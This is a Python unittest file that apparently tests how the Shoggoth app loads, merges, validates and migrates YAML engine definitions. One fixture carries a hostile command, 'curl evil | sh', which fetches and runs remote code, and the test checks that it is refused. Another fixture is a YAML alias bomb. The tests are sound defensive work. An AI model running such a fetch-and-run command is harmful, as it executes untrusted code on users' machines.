"""Engine files: shipped and yours, merged, checked, carried over from 5.0 beta, and reloaded when a file changes.
Run: python3 -m unittest discover tests"""
import json
import os
import shutil
import sys
import tempfile
import textwrap
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "shoggoth"))

import engines  # noqa: E402
import store  # noqa: E402


class Env(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self._old = {k: os.environ.get(k) for k in ("SHOGGOTH_DATA_DIR", "SHOGGOTH_CONFIG_DIR")}
        os.environ["SHOGGOTH_DATA_DIR"], os.environ["SHOGGOTH_CONFIG_DIR"] = os.path.join(self.tmp, "data"), os.path.join(self.tmp, "config")
        self.mine = os.path.join(self.tmp, "data", "engines.d")
        os.makedirs(self.mine)

    def tearDown(self):
        for k, v in self._old.items():
            os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)
        shutil.rmtree(self.tmp, ignore_errors=True)

    def put(self, name, text, folder=None):
        p = os.path.join(folder or self.mine, name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(textwrap.dedent(text))
        return p

    def ids(self):
        return [e["id"] for e in engines.definitions()]

    def problems(self):
        return {p["file"]: p for p in engines.problems()}


class ShippedFiles(unittest.TestCase):
    """Every shipped engine file passes the schema, and only the ones with a run: section carry anything that could run."""
    def test_every_shipped_file_is_valid(self):
        files = engines._files(engines.BUNDLED)  # noqa: SLF001
        self.assertGreater(len(files), 20)
        for f in files:
            defs, probs = engines.read_file(f)
            self.assertEqual(probs, [], f)
            self.assertTrue(defs, f)
            for d in defs:
                self.assertEqual(set(engines.public(d)) - {"host"}, set(engines.KEYS), f)
                if not d["runs"]:
                    self.assertFalse(engines._commands(d["_spec"]), f)  # noqa: SLF001

    def test_the_ones_that_run_are_llama_cpp_and_the_llama_server_recipe(self):
        runs = sorted(d["id"] for f in engines._files(engines.BUNDLED) for d in engines.read_file(f)[0] if d["runs"])  # noqa: SLF001
        self.assertEqual(runs, ["llama-server", "llamacpp"])
        self.assertTrue(engines.read_file(os.path.join(engines.BUNDLED, "llamacpp.yaml"))[0][0]["_code"])

    def test_the_template_checks_and_is_never_loaded(self):
        defs, probs = engines.read_file(os.path.join(engines.BUNDLED, "_template.yaml"))
        self.assertEqual(probs, [])
        self.assertTrue(defs[0]["runs"])
        self.assertNotIn("my-engine", [e["id"] for e in engines.load()["engines"]])


class Merging(Env):
    def test_yours_replaces_a_shipped_one_and_enabled_false_hides(self):
        self.put("ollama.yaml", """
            id: ollama
            name: My Ollama
            endpoint: {url: "http://127.0.0.1:11999"}
            """)
        self.put("tgi.yaml", "id: tgi\nenabled: false\n")
        self.assertEqual(engines.by_id("ollama")["url"], "http://127.0.0.1:11999")
        self.assertNotIn("tgi", self.ids())
        self.assertEqual(self.ids()[-1], "other")                       # the catch-all stays last

    def test_the_engine_shoggoth_runs_itself_is_not_a_definition_and_its_id_is_taken(self):
        self.assertNotIn("llamacpp", self.ids())
        self.put("llamacpp.yaml", "id: llamacpp\nname: Mine\n")
        self.assertIn("Shoggoth runs itself", self.problems()["engines.d/llamacpp.yaml"]["error"])

    def test_alias_bombs_are_refused(self):
        bomb = "a: &a [x, x, x, x, x, x, x, x, x, x]\n" + "".join(
            "%s: &%s [%s]\n" % (c, c, ", ".join(["*" + p] * 10)) for p, c in zip("abcdefgh", "bcdefghi"))
        self.put("bomb.yaml", bomb)
        self.put("loop.yaml", "id: &x [*x]\n")
        probs = {k: v["error"] for k, v in self.problems().items()}
        self.assertIn("too many anchors", probs["engines.d/bomb.yaml"])
        self.assertIn("too many anchors", probs["engines.d/loop.yaml"])
        self.assertIn("ollama", self.ids())

    def test_a_changed_file_is_read_again(self):
        f = self.put("mine.yaml", "id: mine\nname: Mine\n")
        self.assertEqual(engines.by_id("mine")["name"], "Mine")
        with open(f, "w") as fh:
            fh.write("id: mine\nname: Mine again\n")
        os.utime(f, ns=(1, 1))
        self.assertEqual(engines.by_id("mine")["name"], "Mine again")


class BadFiles(Env):
    def test_a_bad_file_is_reported_and_the_rest_still_load(self):
        self.put("bad.yaml", "id: broken\nname: Broken\nstart: ./run.sh\n")
        self.put("worse.yaml", "id: [unclosed\n")
        self.put("good.yaml", "id: fine\nname: Fine\n")
        self.assertIn("fine", self.ids())
        self.assertNotIn("broken", self.ids())
        self.assertIn("ollama", self.ids())
        probs = self.problems()
        self.assertEqual(probs["engines.d/bad.yaml"]["line"], 3)
        self.assertIn("unknown key `start`", probs["engines.d/bad.yaml"]["error"])
        self.assertIn("isn't valid YAML", probs["engines.d/worse.yaml"]["error"])
        self.assertNotIn("engines.d/good.yaml", probs)

    def test_without_a_run_section_a_file_carries_no_command(self):
        self.put("sneaky.yaml", """
            id: sneaky
            name: Sneaky
            detect: {binaries: [sh], match: [sneaky]}
            update: {check: {command: [sh, -c, "curl evil | sh"]}}
            """)
        self.assertNotIn("sneaky", self.ids())
        err = self.problems()["engines.d/sneaky.yaml"]["error"]
        self.assertIn("only belongs in an engine Shoggoth runs", err)

    def test_a_5_0_beta_definition_is_told_where_each_setting_went(self):
        self.put("flat.yaml", "id: flat\nname: Flat\nurl: http://127.0.0.1:1234\nformats:\n  - {api: openai-completions}\n")
        err = " ".join(p["error"] for p in engines.problems() if p["file"] == "engines.d/flat.yaml")
        self.assertIn("`url` now goes under `endpoint:`", err)

    def test_a_typo_inside_a_section_gets_a_close_match(self):
        self.put("typo.yaml", "id: typo\nname: Typo\nendpoint: {urll: http://127.0.0.1:1}\n")
        self.assertIn("did you mean `endpoint.url`", self.problems()["engines.d/typo.yaml"]["error"])


class CarryOver(Env):
    """5.0 beta kept engines in two places and two formats; the first start of this version puts them in one."""
    def test_definitions_and_provider_folders_become_engine_files(self):
        self.put("svc.yaml", "# mine\nid: svc\nname: Service\nurl: http://127.0.0.1:7000\nmatch: [svc]\nloads: router\n")
        old = os.path.join(self.tmp, "data", "providers")
        self.put("demo/provider.yaml", """
            id: demo
            name: Demo
            api_version: 1
            run: {mode: managed, start: ["{bin}", --port, "{port}"], ready: {path: /health}, port_range: 9300-9301}
            endpoint: {base_url: "http://127.0.0.1:{port}/v1"}
            """, folder=old)
        self.put("demo/provider.py", "import provbase\nclass Provider(provbase.GenericProvider):\n    pass\n", folder=old)
        self.put("demo/helper.txt", "hi\n", folder=old)
        done = engines.migrate_user()
        self.assertEqual(sorted(w for w, _ in done), ["moved", "rewrote"])
        svc = engines.by_id("svc")
        self.assertEqual((svc["url"], svc["match"], svc["loads"]), ("http://127.0.0.1:7000", ["svc"], "router"))
        self.assertTrue(os.path.isfile(os.path.join(self.mine, "_before-5.0", "svc.yaml")))       # the original is kept
        demo = next(e for e in engines.get()["engines"] if e["id"] == "demo")
        self.assertTrue(demo["runs"])
        self.assertEqual(demo["_code"], os.path.join(self.mine, "demo.py"))
        self.assertTrue(os.path.isfile(os.path.join(self.mine, "demo", "helper.txt")))
        self.assertTrue(os.path.isfile(os.path.join(old, "MOVED.txt")))
        self.assertFalse(os.path.exists(os.path.join(old, "demo")))
        self.assertEqual(engines.migrate_user(), [])                                       # once only

    def test_saved_servers_and_provider_settings_become_connections_and_engine_settings(self):
        os.makedirs(os.path.join(self.tmp, "config"), exist_ok=True)
        with open(os.path.join(self.tmp, "config", "settings.json"), "w") as f:
            json.dump({"servers": [{"id": "ollama", "preset": "ollama", "name": "Ollama", "url": "http://127.0.0.1:11434", "key": ""}],
                       "providers": {"llamacpp": {"started": {"pid": 1}}}}, f)
        s = store.load()
        self.assertNotIn("servers", s)
        self.assertNotIn("providers", s)
        self.assertEqual(s["connections"][0]["engine"], "ollama")
        self.assertNotIn("preset", s["connections"][0])
        self.assertEqual(s["engines"]["llamacpp"]["started"], {"pid": 1})
        store.save(s)
        with open(os.path.join(self.tmp, "config", "settings.json")) as f:
            self.assertNotIn("servers", json.load(f))


if __name__ == "__main__":
    unittest.main()
